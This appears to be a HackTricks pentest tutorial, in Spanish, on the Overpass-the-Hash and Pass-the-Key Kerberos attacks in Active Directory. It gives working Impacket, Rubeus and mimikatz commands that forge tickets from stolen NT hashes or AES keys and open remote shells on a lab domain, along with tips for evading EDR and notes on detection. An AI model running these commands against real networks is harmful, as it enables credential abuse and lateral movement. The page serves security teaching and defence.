# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass the Hash/Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## Overpass the Hash/Pass the Key (PTK)

El ataque **Overpass the Hash/Pass the Key (PTK)** está diseñado para entornos donde el protocolo NTLM tradicional está restringido y la autenticación Kerberos tiene prioridad. Este ataque aprovecha el hash NTLM o las claves AES de un usuario para solicitar tickets Kerberos, lo que permite el acceso no autorizado a recursos de la red.

En sentido estricto:

- **Over-Pass-the-Hash** suele referirse a convertir el **hash NT** en un TGT Kerberos mediante la clave Kerberos **RC4-HMAC** .
- **Pass-the-Key** es la variante más genérica, en la que ya se dispone de una clave Kerberos, como **AES128/AES256** , y se solicita directamente un TGT con ella.

Esta diferencia importa en entornos reforzados: si **RC4 está deshabilitado** o el KDC ya no lo da por supuesto, **el hash NT por sí solo no basta** y se necesita una **clave AES** (o la contraseña en texto claro para derivarla).

Para ejecutar este ataque, el primer paso consiste en obtener el hash NTLM o la contraseña de la cuenta del usuario objetivo. Una vez obtenida esta información, se puede conseguir un Ticket Granting Ticket (TGT) para la cuenta, lo que permite al atacante acceder a los servicios o equipos para los que el usuario tiene permisos.

El proceso puede iniciarse con los siguientes comandos:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

En situaciones que requieren AES256, se puede utilizar la opción `-aesKey [AES key]`:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` también permite solicitar un **ticket de servicio directamente mediante un AS-REQ** con `-service <SPN>`, lo que puede ser útil cuando se quiere obtener un ticket para un SPN específico sin un TGS-REQ adicional:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Además, el ticket obtenido puede utilizarse con diversas herramientas, como `smbexec.py` o `wmiexec.py`, lo que amplía el alcance del ataque.

Los problemas como _PyAsn1Error_ o _KDC cannot find the name_ suelen resolverse actualizando la biblioteca Impacket o usando el nombre de host en lugar de la dirección IP, para garantizar la compatibilidad con el KDC de Kerberos.

Una secuencia de comandos alternativa con Rubeus.exe muestra otro aspecto de esta técnica:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Este método refleja el enfoque **Pass the Key** , centrándose en hacerse con el ticket y utilizarlo directamente para autenticarse. En la práctica:

- `Rubeus asktgt` envía por sí mismo la **solicitud y respuesta AS-REQ/AS-REP de Kerberos sin procesar** y **no** necesita privilegios de administrador, salvo que se quiera apuntar a otra sesión de inicio de sesión con `/luid` o crear una aparte con `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` inyecta material de credenciales en una sesión de inicio de sesión y, por tanto, **accede a LSASS**, lo que suele requerir privilegios de administrador local o `SYSTEM` y genera más ruido desde la perspectiva de EDR.

Ejemplos con Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Para cumplir con la seguridad operativa y usar AES256, se puede aplicar el siguiente comando:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` es relevante porque el tráfico generado por Rubeus difiere ligeramente del Kerberos nativo de Windows. También hay que tener en cuenta que `/opsec` está pensado para tráfico **AES256** ; usarlo con RC4 suele requerir `/force`, lo que anula buena parte de su utilidad, porque **el uso de RC4 en dominios modernos ya es, por sí mismo, un indicador claro**.

## <span class="translation-source-anchor" id="detection-notes"></span>Notas de detección

Cada solicitud de TGT genera el **evento `4768`** en el controlador de dominio. En las versiones actuales de Windows, este evento contiene campos más útiles de lo que indican publicaciones anteriores:

- `TicketEncryptionType` indica qué tipo de cifrado se utilizó para emitir el TGT. Los valores típicos son `0x17` para **RC4-HMAC**, `0x11` para **AES128** y `0x12` para **AES256**.<sup>[[3]](#references)</sup>
- Los eventos actualizados también exponen `SessionKeyEncryptionType`, `PreAuthEncryptionType` y los tipos de cifrado anunciados por el cliente, lo que ayuda a distinguir la **dependencia real de RC4** de la confusión causada por valores predeterminados heredados.
- Ver `0x17` en un entorno moderno es una buena pista de que la cuenta, el host o la ruta alternativa del KDC todavía permite RC4 y, por tanto, facilita más el uso de Over-Pass-the-Hash basado en hashes NT.

Microsoft ha ido reduciendo progresivamente el uso de RC4 de forma predeterminada desde las actualizaciones de refuerzo de Kerberos de noviembre de 2022, y las directrices publicadas actualmente indican que se debe **eliminar RC4 como tipo de cifrado predeterminado asumido para los controladores de dominio de AD antes de que termine el segundo trimestre de 2026**. Desde una perspectiva ofensiva, eso significa que **Pass-the-Key con AES** es cada vez más la opción fiable, mientras que el **OpTH clásico basado solo en hashes NT** seguirá fallando con más frecuencia en entornos reforzados.<sup>[[3]](#references)</sup>

Para obtener más detalles sobre los tipos de cifrado de Kerberos y el comportamiento relacionado con los tickets, consulta:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Versión más sigilosa

> [!WARNING]
> Cada sesión de inicio de sesión solo puede tener un TGT activo a la vez, así que ten cuidado.

1. Crea una nueva sesión de inicio de sesión con **`make_token`** de Cobalt Strike.
2. A continuación, usa Rubeus para generar un TGT para la nueva sesión de inicio de sesión sin afectar a la existente.

Puedes lograr un aislamiento similar desde el propio Rubeus con una sesión de **tipo de inicio de sesión 9** sacrificable:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Así se evita sobrescribir el TGT de la sesión actual y suele ser más seguro que importar el ticket a la sesión de inicio de sesión existente.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Tarlogic: Kerberos (II): ¿Cómo atacar Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack: Rubeus (repositorio de GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn: detectar y corregir el uso de RC4 en Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

